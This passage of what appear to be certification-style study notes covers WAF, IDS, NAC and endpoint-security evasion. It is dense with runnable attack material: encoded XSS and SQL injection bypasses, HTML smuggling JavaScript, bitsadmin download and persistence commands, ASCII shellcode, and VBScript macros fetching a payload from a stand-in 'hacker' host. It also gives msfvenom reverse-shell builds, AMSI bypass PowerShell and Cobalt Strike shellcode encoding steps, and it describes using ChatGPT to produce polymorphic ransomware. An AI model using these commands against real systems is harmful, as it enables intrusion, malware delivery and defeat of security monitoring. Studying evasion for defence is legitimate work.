- Insert values: `String.fromCharCode(97, 108, 101, 114, 116, 40, 34, 88, 83, 83, 34, 41)` — bypasses WAF

**Using Hex Encoding:**
- Replace entire XSS payload with Hex values to bypass IDS/WAF
- Use online websites (http://www.convertstring.com/EncodeDecode/HexEncode)
- Example encoded value: `%3C%73%63%69%72%70%74%3E%61%6C%65%72%74%28%22%58%53%53%22%29%3C%2F%73%63%72%69%70%74%3E` — bypasses WAF

**Using Obfuscation:**
- Combination of upper- and lower-case letters in XSS payload
- Replaces payload with obfuscated version — bypasses IDS/WAF

### 5.5 Other Techniques for Bypassing WAF

**Using HTTP Header Spoofing:**
- WAF allows specific queries/syntaxes from internal addresses; permits rapid debugging on test environments
- Attackers send requests with spoofed headers to trick WAF/server into believing request from internal network
- Extension headers automatically appended to requests (exploitable):
  - `X-Originating-IP: 127.0.0.1`
  - `X-Forwarded-For: 127.0.0.1`
  - `X-Remote-IP: 127.0.0.1`
  - `X-Remote-Addr: 127.0.0.1`
- Tool: Burp Suite

**Using Blacklist Detection:**
- Attackers fingerprint target WAF to identify blacklisted keywords; create new regex/payloads with keywords not in blacklists
- Example: filtered keywords: and, or, union → blocked: `union select username, pwd from employees`
- Evading query: `1 || (select username, pwd from employees where userID = 1001) = 'admin'`
- Example: filtered: and, or, union, where, limit → blocked: `1 || (select username from employees limit 1) = 'admin'`
- Evading query: `1 || (select username from employees group by userID having userID = 1001) = 'admin'`

**Using Fuzzing/Brute-forcing:**
- Attackers test target WAF with multiple known payloads to evade WAF
- WAF can detect fuzzing/brute-forcing; attackers first send payloads to WAF on local network to identify evasion payloads, then send to target WAF
- Use wordlists: Assetnote Wordlists (https://wordlists.assetnote.io), SecLists (https://github.com)
- Load wordlist into fuzzer; record responses; use random user-agents and proxy chains to evade WAF

**Abusing SSL/TLS Ciphers:**
- Target web servers accept different SSL/TLS ciphers; filtering firewall may not support all server ciphers
- Attackers footprint target WAF to identify supported ciphers (vendor documentation); use sslscan2 (https://github.com) to detect ciphers supported by web server
- If cipher supported by web server but not WAF, use that cipher to evade WAF and connect to target server
- Tools: abuse-ssl-bypass-waf.py (https://github.com), curl (https://curl.se)

### 5.6 Bypassing IDS/Firewall Through HTML Smuggling
HTML smuggling = web attack injecting malicious code into HTML script to compromise web page. Manipulates scripting features (HTML5, JavaScript) to stay hidden from SIEM, firewalls, web proxies, email gateways. Purpose: install malware payload on target when victim accesses malicious link from phishing mail. Attacker creates malicious link via JavaScript-based blob with compatible MIME set to auto-download malware. Tool: HTML Smuggler (develops JS payload for firewall/IDS bypass, delivers via HTML attachment).

**Working of HTML Smuggling:**
1. Attackers embed malware within HTML5 attachment/web page; victim clicks link; malware executes on victim system
2. Executed malware saved with unsuspicious name on device
3. JavaScript-based HTML smuggling:
   - `var myAnchorElement = document.createElement('a'); myAnchorElement.download = 'Myfile.doc';`
   - `var fakeBlob = new Blob([myfakeFile], {type: 'octet/stream'});`
   - `var myfileUrl = window.URL.createObjectURL(fakeBlob); myAnchor.href = myfileUrl; myAnchor.click();`
4. IDS/firewall expects JavaScript/HTML traffic from clients; JavaScript hides blob content to evade detection and allows connection with malicious server

**Signs of HTML Smuggling:**
- ZIP file with JavaScript
- Encrypted attachment
- Suspicious script code within HTML-based file
- Decoding of HTML-based file using Base64

### 5.7 Evading an IDS/Firewall through Windows BITS
BITS (Background Intelligent Transfer Service) = standard Windows service for automatic Windows updates. Organizations disregard BITS traffic (constant software upgrades). Also allows Firefox/Chrome to download/update even if browser closed. Attackers leverage BITS to launch malicious applications/backdoor to bypass security solutions and control system. Files downloaded/uploaded when malware establishes BITS tasks; bypasses IDS/firewalls and hides payload transfer.

**How Attackers Use BITS:**
- BITS transfers asynchronous; program establishing job may not be active when transfer done
- Any executable/command specified using notification commands linked with BITS jobs; attackers keep malicious programs running
- BITS jobs established using bitsadmin command-based interface or API function calls

**Downloading the malicious binary:**
```
bitsadmin /create [jobname]
bitsadmin /addfile [jobname] [Malicious URL] [Local Path]
bitsadmin /resume [jobname]
```

**Creating persistence:**
```
/create persistence
/addfile persistence [Malicious URL] [Local Path]
/SetNotifyCmdLine persistence [Local Path] NULL
/resume persistence
```
- Malicious payload creates scheduled tasks executed in queue; run at system level → considered trusted jobs; allowed to bypass firewalls/IDSes

---

## 6. IDS EVASION TECHNIQUES

### 6.1 Overview
IDS evasion = modifying attacks to fool IDS/IPS into interpreting traffic as legitimate, preventing IDS alert. Many techniques perform evasion differently/effectively.

**IDS Evasion Techniques:**
- Insertion Attack
- Evasion
- DoS Attack
- Obfuscating
- False Positive Generation
- Session Splicing
- Unicode Evasion
- Fragmentation Attack
- Time-To-Live Attacks
- Urgency Flag
- Invalid RST Packets
- Polymorphic Shellcode
- ASCII Shellcode
- Application-Layer Attacks
- Desynchronization
- Domain Generation Algorithms (DGA)
- Encryption
- Flooding

### 6.2 Insertion Attack
Insertion = attacker confuses IDS by forcing it to read invalid packets (system may not accept packet addressed to it). IDS blindly trusts/accepts packet end system rejects. If packet malformed or doesn't reach destination, packet invalid. If IDS reads invalid packet, it gets confused. Attacker inserts data into IDS. Occurs when NIDS less strict in processing packets than internal network. Attacker obscures extra traffic; IDS concludes traffic harmless; IDS gets more packets than destination.

**Example:** IDS searches for "phf" string in HTTP request (PHF CGI attack). Attacker sends "phf" to web server but forces IDS to read "phoneyf" (inserting "oney"). Straightforward insertion: intentionally corrupt IP checksum. IP checksums = 16-bit numbers computed from packet info. If checksum doesn't match, addressed host won't accept it while IDS might consider it part of effective stream. Attacker sends packets with TTL fields crafted to reach IDS but not target computers → IDS and target have different character strings. Attacker sends stream of one-character packets; one character ("X") accepted only by IDS → IDS and end system reconstruct two different strings.

### 6.3 Evasion
Evasion attack = IDS discards packets while host accepting them accepts them. Exploits host computer. Adverse effect on IDS accuracy. Evasion at IP layer allows arbitrary attacks against hosts without IDS realizing. Attacker sends portions of request in packets IDS mistakenly rejects → removal of parts of stream from IDS view. Example: attacker sends malicious sequence byte by byte; if IDS rejects only one byte, cannot detect attack. IDS gets fewer packets than destination.

**Example:** Attacker opens TCP connection with data packet. TCP handshake packets can bear data. IDS not accepting data in these packets vulnerable to evasion attack.

### 6.4 Denial-of-Service Attack (DoS) Against IDS
Multiple DoS types work against IDS. Attacker identifies network processing point requiring resource allocation → condition where all resource consumed. Resources affected: CPU cycles, memory, disk space, network bandwidth. Attackers monitor/attack IDS CPU capabilities (IDS needs half CPU cycle to read packets, detect purpose, compare with saved network state). Attacker verifies most computationally expensive network processing operations, compels IDS to spend all time on useless work.

IDS requires memory: generating pattern matches, saving TCP connections, maintaining reassembly queues, producing buffers. Attacker verifies processing operations requiring IDS memory allocation, forces IDS to assign all memory for meaningless information.

IDS stores activity logs on disk; stored events occupy disk space; limited disk space. Attackers occupy significant disk space by creating/storing large number of useless events → renders IDS useless for storing real events.

Network IDS record activity on monitored networks; competent because networks rarely full capacity; few monitoring systems cope with extremely busy network. IDS (unlike end system) must read everyone's packets, not just those sent to it. Attacker overloads network with meaningless information, prevents IDS from keeping up.

Many IDS employ central logging servers exclusively for IDS alert logs. If attackers know central log server IP, they could slow down/crash it using DoS. After shutting down server, attacks go unnoticed (alert data no longer logged).

**DoS against IDS results:**
- Causes device to lock up
- Causes personnel unable to investigate all alarms
- Causes more alarms than management systems can handle
- Fills disk space, preventing attacks from being logged
- Consumes device processing power, allowing attacks to sneak by

### 6.5 Obfuscating
Obfuscation = making code difficult to understand/read. Obfuscator converts straightforward program into one working same way but harder to understand. IDS evasion technique: attacker encodes attack packet payload so destination host can decode but IDS cannot. Attacker manipulates path referenced in signature to fool HIDS. Using Unicode characters, attacker encodes attack packets IDS wouldn't recognize but IIS web server can decode. Polymorphic code circumvents signature-based IDS by creating unique attack patterns (no single detectable signature). Attackers perform obfuscated attacks on encrypted protocols (HTTPS). Digital steganography bypasses IDS and deploys malware on target beyond IDS.

### 6.6 False Positive Generation
Mode does not attack target; does something ordinary. IDS generates alarm when no condition warrants it. Similar to DoS: create significant alert data IDS logs. Attackers construct malicious packets known to trigger alerts within IDS, forcing large number of false reports. Creates log "noise" to blend real attacks with fake ones. Difficult to differentiate legitimate attacks from false positives. If attackers know the IDS, they can generate false positives specific to that IDS; use false positive alerts to hide real attack traffic. Attackers bypass IDS unnoticed (difficult to differentiate attack traffic from large volume of false positives).

### 6.7 Session Splicing
Session splicing = IDS evasion exploiting how some IDS do not reconstruct sessions before pattern-matching data. Network-level evasion to bypass IDS; attacker splits attack traffic into excessive number of packets such that no single packet triggers IDS. Attacker divides packet data into small portions of a few bytes; evades string match while delivering data. IDS cannot handle excessive small packets; fails to detect attack signatures. Effective against IDS not reconstructing packets before checking against signatures. Attackers knowing the IDS add delays between packets to bypass reassembly checking. Many IDS reassemble communication streams; if packet not received within reasonable period, IDS stops reassembling/handling stream. If application under attack keeps session active longer than IDS spends reassembling, IDS stops. Sessions after IDS stops reassembling susceptible to malicious data theft. IDS won't log attack attempt after successful splicing. Tool: Nessus.

### 6.8 Unicode Evasion Technique
Unicode = character coding system for encoding/processing/displaying texts for universal languages. Standards (Java, LDAP, XML) require Unicode; many OS/applications support it. Attackers implement attack via different character encodings ("code points") in Unicode code space. Most common: UTF-8, UTF-16.

**Examples:** UTF-16: "/" = "%u2215", "e" = "%u00e9"; UTF-8: "©" = "%c2%a9", "≠" = "%e2%89%a0."

**Problems with Unicode:** All code points treated differently, but multiple representations of single character exist. Some code points alter previous code points. Applications/OS may assign same representation to different code points. Complexity → IDS mishandles Unicode (multiple interpretations of same characters). Example: "\\" = 5C, C19C, E0819C → pattern-matching signatures difficult. Attackers convert attack strings into Unicode characters to avoid pattern/signature matching. Encode URLs in HTTP requests using Unicode to bypass HTTP-based attack detection at IDS.

### 6.9 Fragmentation Attack
IP packets follow standard MTU size; if exceeded, split into multiple fragments ("fragmentation"). IP header contains fragment ID, offset, length, flags, etc. Network flow irregular; systems keep fragments, wait for future fragments, reassemble in order. Fragmentation = attack vector when fragmentation timeouts vary between IDS and host. Attackers exploit fragment reassembly timeout (varies system to system).

**Attack Scenario 1 (IDS timeout < host timeout):**
- IDS fragment reassembly timeout = 10s; target = 20s
- Attacker sends second fragment 15s after first
- IDS drops fragment (received after its timeout); target host reassembles fragments
- Attacker continues sending fragments at 15s intervals until payload reassembled at target
- Victim receives attack code; IDS doesn't detect/generate alerts (drops fragments)

**Attack Scenario 2 (IDS timeout > host timeout):**
- IDS timeout = 60s; host timeout = 30s
- Attacker fragments attack packet into four: frag-1, frag-2, frag-3, frag-4
- Sends frag-2 and frag-4 with false payloads (frag-2', frag-4') received by both IDS and victim
- Waits for victim's reassembly timeout; victim hasn't received frag-1 → drops fragments (no ICMP error)
- Attacker sends frag-1, frag-3 with legitimate payload
- Victim has frag-1, frag-3; IDS has frag-1, frag-2', frag-3, frag-4'
- frag-2' and frag-4' have false payloads; IDS performs TCP reassembly but drops packet (invalid checksum for frag-2', frag-4')
- Attacker sends frag-2, frag-4 again with valid payload; IDS has only these two (previous reassembled and dropped); victim has all fragments (frag-1, frag-3, frag-2, frag-4) with valid payloads → reassembles → reads packet as valid

### 6.10 Time-To-Live (TTL) Attacks
TTL field indicates how many hops packet can take before network node discards it. Each router decrements by 1; TTL reaches 0 → packet dropped, ICMP alert sent to sender. Hosts set TTL high to reach destination. Different OS use different default initial TTL values. Attackers guess number of routers between them and sending machine, assume initial TTL, guess OS running (prelude to attack). SmartDefense can change TTL field of all packets to given number. Requires prior knowledge of victim network topology (obtained via traceroute).

**Scenario (router between IDS and victim):**
- Attacker breaks malicious data packet into three fragments
- Sends frag 1 with higher TTL → received by victim and IDS
- Sends frag-2' with false payload and TTL=1 → received by IDS; victim doesn't receive (router discards, TTL=0)
- Sends frag-3 with correct payload and higher TTL → reaches IDS and victim
- IDS performs TCP reassembly on fragments 1, 2', 3; victim waits for frag-2
- Attacker sends frag-2 with valid payload; victim reassembles 1, 2, 3 → gets attack code; IDS has only frag-2 (already reassembled, stream cleared)

### 6.11 Urgency Flag
TCP urgency flag marks data as urgent; urgency pointer points to beginning of urgent data. When URG set, TCP sets Urgent Pointer field to 16-bit offset pointing to last byte of urgent data. Some IDS don't consider TCP urgency feature; process all packets; target system processes only urgent data. Attackers exploit this (place garbage before urgency data). Pointer and IDS read that data without end host's urgency flag consideration → IDS has more data than end host processes → IDS and target have different packet sets → attackers pass attack traffic.

**Example (RFC 1122):** If TCP segment has urgency pointer, one byte after urgent data lost.
- Packet 1: XYZ
- Packet 2: LMN (Urgency Pointer: 3)
- Packet 3: PQR
- End result: XYZLMNQR

### 6.12 Invalid RST Packets
TCP uses 16-bit checksums for error checking; adds checksum to every segment checked at receiving end. Checksum differs from expected → TCP drops packet at receiver. TCP uses RST packet to end two-way communications. Attackers send RST packets with invalid checksum → IDS stops processing stream (thinks communication ended). End host checks packet, verifies checksum, drops if invalid. Some IDS interpret as actual termination; stop reassembling communication. Attackers continue communicating with end host while confusing IDS (end host accepts packets following invalid-checksum RST packet).

### 6.13 Polymorphic Shellcode
Signature-based NIDS identifies attack by matching attack signatures with incoming/outgoing data. Many IDS identify signatures for commonly used strings in shellcode. Polymorphic shellcode includes multiple signatures → difficult to detect. Attackers encode payload using technique, place decoder before payload → shellcode completely rewritten each time sent → evades detection. Attackers hide shellcode by encrypting with unknown algorithm + include decryption code in attack packet. Use existing buffer-overflow exploit; set "return" memory address on overflowed stack to entrance point of decryption code. Difficult for IDS to identify as shellcode. When attackers modify/transform attacks, NIDS cannot recognize them. Evades commonly used shellcode strings; shellcode signatures unusable.

### 6.14 ASCII Shellcode
ASCII shellcodes contain only ASCII standard characters. Bypass character restrictions in string input code. Bypass IDS pattern matching signatures (hide strings like polymorphic shellcodes). IDS pattern matching inefficient with ASCII values. Restrictive (limits shellcode; not all assembly instructions convert to ASCII). Bypass using other instructions/combinations converting to ASCII character representation.

**Example (runs "/bin/sh" shell):**
```c
char shellcode[] =
"LLLLYhb0pLX5b0pLHSSPPWQPPaPWSUTBRDJfh5tDS"
"RajYX0Dka0TkafhN9fYf1Lkb0TkdjfY0Lkf0Tkgfh"
"6rfYf1Lki0tkkh95h8Y1LkmjpY0Lkq0tkrh2wnuX1"
"Dks0tkwjfX0Dkx0tkx0tkyCjnY0LkzC0TkzCCjtX0"
"DkzC0tkzCj3X0Dkz0TkzC0tkzChjG3IY1LkzCCCC0"
"tkzChpfcMX1DkzCCCC0tkzCh4pCnY1Lkz1TkzCCCC"
"fhJGfXf1Dkzf1tkzCCjHX0DkzCCCCjvY0LkzCCCjd"
"X0DkzC0TkzCjWX0Dkz0TkzCjdX0DkzCjXY0Lkz0tk"
"zMdgvvn9F1r8F55h8pG9wnuvjrNfrVx2LGkG3IDpf"
"cM2KgmnJGgbinYshdvD9d";
```

### 6.15 Application-Layer Attacks
Media files (images, audios, videos) compressed for rapid transfer as smaller chunks. Attackers find flaws in compressed data; IDS signatures cannot identify attack code within compressed data. Applications dealing with media files employ compression to increase transfer speed. Flaw in these applications → entire attack occurs within compressed data; IDS can't check compressed file format for signatures. Enables exploitation of compressed data vulnerabilities. Many IDS look for specific conditions allowing attack; attack takes many forms. Example: integer overflow vulnerabilities using several different integer values. Combined with compressed data → signature detection extremely difficult.

### 6.16 Desynchronization
**Pre-Connection SYN:** Send initial SYN before real connection established, with invalid TCP checksum. IDS can ignore/accept subsequent SYNs. If SYN received after TCP control block opened, IDS resets sequence number to match newly received SYN. Attackers send fake SYN packets with completely invalid sequence number → desynchronizes IDS → stops IDS from monitoring legitimate and attack traffic. If IDS smart, doesn't check TCP checksum. If IDS checks checksum, attack synchronized and bogus sequence number sent to IDS before real connection.

**Post-Connection SYN:** Attackers desynchronize IDS from actual sequence numbers kernel honors. Send post-connection SYN packet in data stream with divergent sequence numbers but meeting criteria accepted by target host. Target ignores SYN (references already-established connection). Attack intends to get IDS to resynchronize sequence numbers to new SYN packet; IDS ignores legitimate data (waiting for different sequence number). After resynchronizing IDS with SYN, send RST packet with new sequence number, close IDS's connection notion.

### 6.17 Domain Generation Algorithms (DGA)
DGA = software program generating numerous new domain names and executing malware code. Evades traditional detection (security gateways, signature filters blocking static IPs/domains). Helps change domains frequently; dynamically identify C2 destination rather than static IPs/domains.

DGAs use character sequences to generate many random domain names (assembly points for C2 communication). Creates "gibberish" strings (e.g., 'isdfcbdjdnfuylt.ru'). Algorithm runs on attacker's device and server; begins with shared starting point called "seed" (number/phrase recognizable by both). Seed creates specific domains and decides communication channel during attack. If detection engines detect/block domain, attackers change domain to remain connected to C2 (based on patterns both know).

**Types of DGAs:**
| Type | Description | Example |
|------|-------------|---------|
| Character-based | Random seeds create domain names with letters/numbers | ab5cde8.com, xy12z34.net |
| PRNG-based | Random seed (often system date/time) creates predictable sequences | seed 837291056 → hbeajidfg.com |
| Dictionary-based | Randomly combines words creating readable domains | applebanana.com, orangekiwi.net |
| High-collision | Mimics real domains using popular TLDs (.com, .org, .net) | test.com, demo.org |

### 6.18 Encryption
Network-based IDS analyzes traffic source to destination. If attacker establishes encrypted session with target (SSH, SSL, VPN tunnel), IDS won't analyze packets through encrypted communications. Attacker sends malicious traffic using secure channels → evades IDS security.

### 6.19 Flooding
IDS use memory/processor speed to analyze traffic. Attackers flood IDS resources with noise/fake traffic to exhaust them. Once successful, attackers send malicious traffic toward target behind IDS (little/no intervention). True attack traffic goes undetected.

---

## 7. EVIDING NAC AND ENDPOINT SECURITY

### 7.1 NAC and Endpoint Security Evasion Techniques

**NAC (Network Access Control):** Security control blocking unauthorized/unknown devices/hosts from internal services. Attackers bypass NAC using:

| Technique | Description |
|-----------|-------------|
| VLAN hopping | Gain access through DTP; set switch mode to "dynamic auto" or "dynamic desirable"; establish trunk to access all VLANs |
| Using a pre-authenticated device | Gain access to authenticated device; use it to bypass NAC |

**Endpoint Security:** Extra layer for end-user devices (desktops, laptops, tablets, printers) against malware/threats. Attackers bypass EDR:

| Technique | Description |
|-----------|-------------|
| VLAN Hopping | Access all VLANs via DTP trunking |
| Using Pre-authenticated Device | Use authenticated device to bypass NAC |
| Ghostwriting | Modify malware structure without affecting functionality |
| Using application whitelisting | DLL hijacking with whitelisted apps |
| Dechaining macros | VBScript macro-based evasion |
| Clearing memory hooks | Unhook EDR DLLs |
| Process injection | Inject code into running processes |
| Using LoLBins | Living-off-the-land binaries |
| CPL side-loading | Malicious .cpl files |
| Using ChatGPT | Polymorphic malware generation |
| Using Metasploit templates | AV evasion via templates |
| Windows AMSI | Bypass Antimalware Scan Interface |
| Hosting phishing sites | Host on legitimate cloud infrastructure |
| Passing encoded commands | Base64/hex encoded commands |
| Fast flux DNS method | Rapidly change IP/DNS names |
| Timing-based evasion | Sandbox evasion via time delays |
| Signed binary proxy execution | Use trusted signed utilities |
| Shellcode encryption | XOR/RC4/AES encrypted shellcode |
| Reducing entropy | Make binary appear less suspicious |
| Escaping the (local) AV sandbox | Delay shellcode execution |
| Disabling ETW | Patch EtwEventWrite in ntdll.dll |
| Direct syscalls / Evading "Mark of the Syscall" | Direct system calls bypassing ntdll hooks |
| Spoofing thread call stack | Overwrite return address during Sleep() |
| In-memory encryption of beacon | XOR encrypt shellcode during sleep |

### 7.2 Bypassing NAC Using VLAN Hopping
Attackers use VLAN hopping to access network via DTP. To set up trunk with switch, DTP packets forwarded by setting switch mode to "dynamic auto" or "dynamic desirable." Established trunk allows access to all VLANs.

**VLAN Hopping Tools:**

| Tool | Source | Command |
|------|--------|---------|
| **VLANPWN** | https://github.com | Simple script for VLAN enumeration and hopping; two Python scripts: |
| | | DoubleTagging.py: `python3 DoubleTagging.py --interface eth0 --nativevlan 1 --targetvlan 20 --victim [IP] --attacker [IP]` |
| | | DTPHijacking.py: `python3 DTPHijacking.py --interface eth0` |

### 7.3 Bypassing NAC Using Pre-authenticated Device
Attackers gain access to authenticated device; use it to bypass NAC. Place attacker's device (e.g., Raspberry Pi) between pre-authenticated device and authentication server so traffic flows through attacker's device.

**Tools:**
| Tool | Source |
|------|--------|
| nac_bypass_setup.sh | https://github.com — Raspberry Pi + two network adapters between switch and authenticated device |
| FENRIR | https://github.com |
| NACkered | https://github.com |
| Silentbridge | https://github.com |
| BITM | https://github.com |

### 7.4 Bypassing Endpoint Security Using Ghostwriting
Ghostwriting = modifying malware code structure without affecting functionality (deconstruct assembly code, add arbitrary code). Bypasses endpoint security agents (antivirus); hides malware from signature-based detection.

**Ghostwriting.sh (https://github.com):** Bypasses antivirus using binary deconstruction, arbitrary assembly code insertion, reconstruction. Uses built-in Metasploit tools. Automates process.

**Steps:**
1. `cd /opt/ghostwriting/`
2. `sudo ./ghostwriting.sh`
3. Script downloads/installs missing dependencies; creates MeterPreter reverse TCP binary connecting to machine's private IP; disassembles executable, inserts junk code for signature evasion; reassembles binary with junk code; opens web server on machine's IP (port 8000) for file transfer to victim

### 7.5 Bypassing Endpoint Security Using Application Whitelisting
Application whitelisting = Windows security feature defending against insecure/malicious application execution. List of signed applications allowed to run. When executing legitimate signed application, looks for required DLLs in current location then other locations.

**DLL Hijacking:** Attackers place malicious DLL with legitimate name in same directory as executable; malicious DLL executed along with application to disable endpoint security. Abuses Windows DLL search order. Maintains persistence, elevates privileges, avoids detection.

Tools: rundll32.exe, regsvr32.exe, PowerShell.
```
regsvr32.exe /s /n /u /i:"C:\path_to_malicious.dll"
```

### 7.6 Bypassing Endpoint Security by Dechaining Macros
Microsoft Office macros automate processes; based on VBScript. Attackers create VBA-based malicious codes. Dechaining macros evades endpoint detection; modifies memory, registry, Windows files via VBScript. Evades dynamic and static analysis.

**Techniques:**

**Spawning through ShellCOM:**
```vbs
Set obj = GetObject("new:C08AFD90-F2A1-11D1-8455-00A0C91F3880")
obj.Document.Application.ShellExecute "calc.exe", Null, "C:\\Windows\\System32", Null, 0
```

**Spawning using XMLDOM:**
```vbs
Set xml = CreateObject("Microsoft.XMLDOM")
xml.async = False
Set xsl = xml
xsl.load("file://|http://hacker/malicous_payload.xsl")
xml.transformNode xsl
```

**Spawning through WmiPrvse.exe:**
```vbs
Set objWMIService = GetObject("winmgmts:{impersonationLevel=impersonate}!\\.\root\cimv2")
Set objStartup = objWMIService.Get("Win32_ProcessStartup")
Set objConfig = objStartup.SpawnInstance_
Set objProcess = GetObject("winmgmts:root\cimv2:Win32_Process")
errReturn = objProcess.Create("calc.exe", Null, objConfig, intProcessID)
```

**Creating Scheduled Tasks:**
```vbs
Set service = CreateObject("Schedule.Service")
Call service.Connect
Dim td: Set td = service.NewTask(0)
td.RegistrationInfo.Author = "McAfee Corporation"
td.settings.StartWhenAvailable = True
td.settings.Hidden = False
Dim triggers: Set triggers = td.triggers
Dim trigger: Set trigger = triggers.Create(1)
Dim startTime: ts = DateAdd("s", 30, Now)
startTime = Year(ts) & "-" & Right(Month(ts), 2) & "-" & Right(Day(ts), 2) & "T" & Right(Hour(ts), 2) & ":" & Right(Minute(ts), 2) & ":" & Right(Second(ts), 2)
trigger.StartBoundary = startTime
trigger.ID = "TimeTriggerId"
Dim Action: Set Action = td.Actions.Create(0)
Action.Path = "C:\Windows\System32\calc.exe"
Call service.GetFolder("\").RegisterTaskDefinition("AVUpdateTask", td, 6, , , 3)
```

**Registry Modification:**
```vbs
Set objRegistry = GetObject("winmgmts:\\.\root\default:StdRegProv")
objRegistry.SetStringValue &H80000001, "Software\Microsoft\Windows\CurrentVersion\Run", "key1", "value1"
```

**Dropping Files:**
```vbs
Path = CreateObject("WScript.Shell").SpecialFolders("Startup")
Set objFSO = CreateObject("Scripting.FileSystemObject")
Set objFile = objFSO.CreateTextFile(Path & "\sample.bat", True)
objFile.Write "notepad.exe" & vbCrLf
objFile.Close
```

**Downloading Content:**
```vbs
Dim xHttp: Set xHttp = CreateObject("Microsoft.XMLHTTP")
Dim bStrm: Set bStrm = CreateObject("Adodb.Stream")
xHttp.Open "GET", "https://the.earth.li/~sgtatham/putty/latest/w64/putty.exe", False
xHttp.Send
With bStrm
    .Type = 1
    .Open
    .write xHttp.responseBody
    .savetofile Environ("APPDATA") & "\sample.exe", 2
End With
```

**Embed File and Drop:**
```
msfvenom -p generic/custom PAYLOADFILE=/home/user1/Downloads/calc.exe -a x64 --platform windows -f vba-exe
```

### 7.7 Bypassing Endpoint Security by Clearing Memory Hooks
Memory hooking = EDR approach monitoring/changing application execution. Hooks placed by EDR agent collect info for behavior-based analysis. Hooks send info to EDR agent (kernel-level privileged). Detects RCE, lateral movement, privilege escalation in real time.

**Bypass:** Attackers unhook EDR DLLs in memory. Find application's DLLs, associated functions, exported syscalls. Use x64dbg debugger to identify hooked syscalls stored in memory. Create payload overwriting hooks (restore exact bytes). Reload memory location holding hooks, erase EDR hooks. After restoring syscalls, EDR DLL exists on disk but doesn't receive info (hooks gone).

**Alternative:** Use own assembly and syscalls to execute malicious payload without EDR detection (syscalls not exported from system DLLs; EDR hooks don't trigger). Set variables/registry values for own syscalls; know syscall IDs (change by OS version).

### 7.8 Bypassing Endpoint Security by Process Injection
Process injection = injecting malware code into memory of running processes. Malware evades detection (security software overlooks internal state monitoring). Part of persistence, privilege escalation, other malicious activities. Windows API: VirtualAllocEx(), WriteProcessMemory(), CreateRemoteThread().

- **VirtualAllocEx():** Allocates memory within target process address space; reserves block for malicious payload
- **WriteProcessMemory():** Writes data into remote process memory space (malicious code); called after VirtualAllocEx()
- **CreateRemoteThread():** Creates new thread in target process address space; directs it to execute injected code

### 7.9 Bypassing EDR Using LoLBins
LoLBins = legitimate system tools preinstalled on OS or from trusted sources (Microsoft). Attackers exploit for malware installation/persistence. Activities appear normal/authorized; evade defensive solutions; execute C2 agents without triggering EDR alerts.

**Steps (Deimos C2 example):**
1. Payload Generation: Agent configured in Deimos C2 (Golang C2 framework) to communicate via HTTPS; download agent; upload to external HTTP server
2. Agent Download: `C:\> ConfigSecurityPolicy.exe [http://example.com/payload]`
3. Agent Execution: `C:\> CustomShellHost.exe` (replace Explorer.exe with custom application)

### 7.10 Bypassing Endpoint Security by CPL Side-Loading
CPL files = Windows control panel files for organizing/accessing tools. Attackers exploit via legitimate .cpl files (Control Panel applets). Also called CPL sideloading; mimics original CPL applet; malicious activities appear benign.

**Steps:** When user executes legitimate CPL file, malicious code embedded within loads (via specific function or Windows handling vulnerability). Attackers trick Windows into loading CPL through another legitimate application/process (not directly). Rename harmful .dll files to .cpl; register at specific Windows registry location. Even if DLLs don't follow CPL rules/no certain functions, loaded via DllEntryPoint when control panel opened.

**CPLResourceRunner (https://github.com):**
1. Use Cobalt Strike to generate fully staged x86 payload (beacon.bin)
2. Execute ConvertShellcode.py on beacon.bin → shellcode.txt
3. `cat shellcode.txt |sed 's/[, ]//g; s/0x//g;' |tr -d '\n' |xxd -p -r |gzip -c |base64 > b64shellcode.txt`
4. Copy encoded content from b64shellcode.txt to Resources.txt
5. Collect resources in x86 format; copy CPLResourceRunner.dll into new file named maliciousnew.cpl

### 7.11 Bypassing Endpoint Security Using ChatGPT
Attackers employ ChatGPT to develop polymorphic malware bypassing conventional endpoint security. Mutate malicious code into multiple versions; change API call usage to complicate detection. Change code to base64.

**Approach:**
1. Obtaining code: ChatGPT generates function code locating files ransomware targets; file-encryption utility code
2. Validation: C2 server directs malware to encrypt file with specific key; attackers ask ChatGPT for encryption function; malware obtains function as text; creates test file with known content, encrypts with same key; sends encrypted test file to C2; C2 attempts decryption; once validated, C2 instructs malware to encrypt required files
3. Execution: Run code via Python built-ins (compile, exec, eval); malware deletes received code, evades security systems

### 7.12 Bypassing Antivirus Using Metasploit Templates
**Steps:**
1. `msfvenom -p windows/shell_reverse_tcp lhost=[Target IP] lport=444 -f exe > /home/attacker/Windows.exe`
2. Test with VirusTotal; open template.c, decrease payload size (4096 → 4000):
   ```c
   #define SCSIZE 4000
   char payload[SCSIZE] = "PAYLOAD:";
   char comment[512] = "";
   int main(int argc, char **argv) {
       (*(void (*) () ) payload) ();
       return(0);
   }
   ```
3. `i686-w64-mingw32-gcc template.c -lws2_32 -o evasion.exe`
4. `msfvenom -p windows/shell_reverse_tcp lhost=[Target IP] lport=444 -x /usr/share/metasploit-framework/data/templates/src/pe/exe/evasion.exe -f exe > /home/attacker/bypass.exe`
5. Test bypass.exe with VirusTotal (detection rate decreased)

### 7.13 Bypassing Windows AMSI
AMSI = Windows API enhancing malware protection; integrates with antimalware (signature/reputation-based detection). Attackers bypass by manipulating URLs, functions, internal files.

| Technique | Description | Command |
|-----------|-------------|---------|
| **PowerShell Downgrade** | Downgrade PowerShell to 2.0 to evade AMSI; execute amsiutils blocked by AMSI | `powershell -version 2` |
| **Obfuscation** | Make code complex/unreadable; break strings, concatenate with +; AmsiTrigger scans scripts | `Invoke-Mimikatz` → `"Inv"+"o"+"ke"+"-Mimi"+"katz"` |
| **Forcing an error** | amsiInitFailed() returns 0 (success); modify to Boolean True → error during AMSI initialization; bypass via memory allocation, modify AmsiUtils values | `$mem = [System.Runtime.InteropServices.Marshal]::AllocHGlobal(9076); [Ref].Assembly.GetType("System.Management.Automation.AmsiUtils").GetField("amsiSession",$null); [Ref].Assembly.GetType("System.Management.Automation.AmsiUtils").GetField("amsiContext",[IntPtr]$mem)` |
| **Memory Hijacking** | Hook AmsiScanBuffer(), force return AMSI_RESULT_CLEAN; download/load ASBBypass.dll | `[System.Reflection.Assembly]::LoadFile("[Path to ASBBypass.dll]"); [Amsi]::Bypass()` |

### 7.14 Other Techniques for Bypassing Endpoint Security

| Technique | Description |
|-----------|-------------|
| Hosting Phishing Sites on Popular Infrastructure | Use Google Cloud, AWS to host phishing sites (not blacklisted); C2 servers; steganography in social media multimedia |
| Passing Encoded Commands | Base64/hex encoded commands to cover arguments/code |
| Fast Flux DNS Method | Rapidly change IP addresses and DNS names; botnets; circumvent blacklists; hide C2 behind reverse proxies |
